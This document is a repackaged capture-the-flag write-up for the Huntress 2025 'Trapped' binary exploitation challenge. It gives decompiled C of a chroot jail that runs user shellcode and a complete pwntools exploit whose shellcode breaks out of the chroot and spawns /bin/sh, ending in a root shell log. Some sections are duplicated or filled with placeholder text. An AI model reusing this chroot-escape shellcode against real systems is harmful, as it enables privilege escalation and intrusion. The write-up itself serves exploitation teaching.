# 01 Trapped

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8A439C18246F7B32`
> Repository: r34w0k3n/huntress2025
> Original path: Challenges/Day 29/01 - Trapped.md
> Source: https://github.com/r34w0k3n/huntress2025/blob/e8395f3ac8eff608ab82671ec61d68ab1e0e9867/Challenges/Day%2029/01%20-%20Trapped.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Huntress 2025
**Difficulty:** 

## Description

Category: Binary Exploitation Author: Wittner The trapped file was a simple x64 ELF binary that implemented a chroot and then executed user provided shellcode: Due to the use of setreuid(), the effective UID was maintained inside the chroot, making it trivial for to escape. All that was required was to provide a filename without flag in it and then some shellcode, which got stored in an RWX region allocated by mmap and then called via buf(). I wrote the following exploit in Python to automate the process: That's not the smallest or most optimal shellcode in the world, but that doesn't matter much for this challenge. Flag: <REDACTED_FLAG> Files: solve.py trapped

## Concept

Category: Binary Exploitation Author: Wittner The trapped file was a simple x64 ELF binary that implemented a chroot and then executed user provided shellcode: Due to the use of setreuid(), the effective UID was maintained inside the chroot, making it trivial for to escape. All that was required was to provide a filename without flag in it and then some shellcode, which got stored in an RWX region allocated by mmap and then called via buf(). I wrote the following exploit in Python to automate the process: That's not the smallest or most optimal shellcode in the world, but that doesn't matter much for this challenge. Flag: <REDACTED_FLAG> Files: solve.py trapped

## Objective

Reproduce the documented solution for 01 Trapped and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

python, pwntools, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  __uid_t v3; // eax
  int fd; // [rsp+0h] [rbp-C0h]
  void (*buf)(void); // [rsp+8h] [rbp-B8h]
  char templatea[32]; // [rsp+10h] [rbp-B0h] BYREF
  char haystack[136]; // [rsp+30h] [rbp-90h] BYREF
  unsigned __int64 v9; // [rsp+B8h] [rbp-8h]

  v9 = __readfsqword(0x28u);
  strcpy(templatea, "/tmp/jail-XXXXXX");
  setup(argc, argv);
  v3 = geteuid();
  setreuid(v3, 0xFFFFFFFF);
  if ( mkdtemp(templatea) )
  {
    printf("Creating jail at: %s\n", templatea);
    puts("Which file would you like to open?");
    __isoc99_scanf("%s", haystack);
    if ( strstr(haystack, "flag") )
    {
      puts("Cannot open flag based files");
      return 1;
    }
    else if ( chroot(templatea) )
    {
      perror("chroot");
      return 1;
    }
    else
    {
      fd = open("/flag", 65);
      write(fd, "<REDACTED_FLAG>", 0xAuLL);
      close(fd);
      buf = (void (*)(void))mmap((void *)0x1337000, 0x1000uLL, 7, 34, 0, 0LL);
      if ( buf != (void (*)(void))20148224 )
        perror("mmap");
      puts("What would you like me to run next? ");
      if ( (unsigned int)read(0, buf, 0x1000uLL) )
        buf();
      else
        puts("Nothing read in, goodbye");
      return 0;
    }
  }
  else
  {
    perror("mkdtemp");
    return 1;
  }
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
#!/usr/bin/env python3
from pwn import *
import sys
import re

def exploit(host, port):
    # My teammate saturn already yelled at me for this style. I KNOW...
    shellcode = b"".join([asm(o, arch="amd64", os="linux", bits=64) for o in [
        ## We're in /tmp/something, so double traverse to /.
        "xor rdi, rdi",
        "mov rdi, 0x2E2E", # "..\0"
        "push rdi",
        "mov rdi, rsp",  # use stack pointer as path string
        "mov rax, 0x50", # chdir() syscall
        "syscall",
        "mov rax, 0x50", # chdir() syscall
        "syscall",
        
        ## Change chroot to the current directory which is /.
        "xor rdi, rdi",
        "mov rdi, 0x2E", # "."
        "push rdi",
        "mov rdi, rsp",  # use stack pointer as path string
        "mov rax, 0xA1", # chroot() syscall
        "syscall",
        
        ## execve("/bin/sh", ["/bin/sh", null], null);
        "xor rdi, rdi",
        "push rdi",
        "mov rdi, 0x68732F6E69622F2F", # "//bin/sh" - extra slash to pad out the null byte
        "push rdi",
        "mov rdi, rsp",  # use stack pointer as path string
        "xor rsi, rsi",
        "push rsi",
        "push rdi",
        "mov rsi, rsp",  # use stack pointer as argv array
        "xor rdx, rdx",
        "mov rax, 0x3B", # execve() syscall
        "syscall",
    ]])

    sock = remote(host, port)
    sock.recvuntil(b"Which file would you like to open?")
    sock.sendline(b"test")
    sock.recvuntil(b"What would you like me to run next?")
    sock.sendline(shellcode)
    sock.interactive()

def usage():
    print("Usage: %s  " % sys.argv[0])
    sys.exit()
    
def main():
    if len(sys.argv) < 3:
        usage()
        
    if not re.match("^\d{1,3}\.^\d{1,3}\.^\d{1,3}\.^\d{1,3}$", sys.argv[1]):
        usage()
        
    try:
        exploit(sys.argv[1], int(sys.argv[2]))
    except:
        usage()

if __name__ == "__main__":
    main()
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
python solve.py {target_ip} 9999
[+] Opening connection to {target_ip} on port 9999: Done
[*] Switching to interactive mode

id
uid=0(root) gid=0(root) groups=0(root),0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)
cat /flag.txt
<REDACTED_FLAG>
```

## Source

- Repository: `r34w0k3n/huntress2025`
- Path: `Challenges/Day 29/01 - Trapped.md`
- Commit: `e8395f3ac8eff608ab82671ec61d68ab1e0e9867`
- URL: https://github.com/r34w0k3n/huntress2025/blob/e8395f3ac8eff608ab82671ec61d68ab1e0e9867/Challenges/Day%2029/01%20-%20Trapped.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
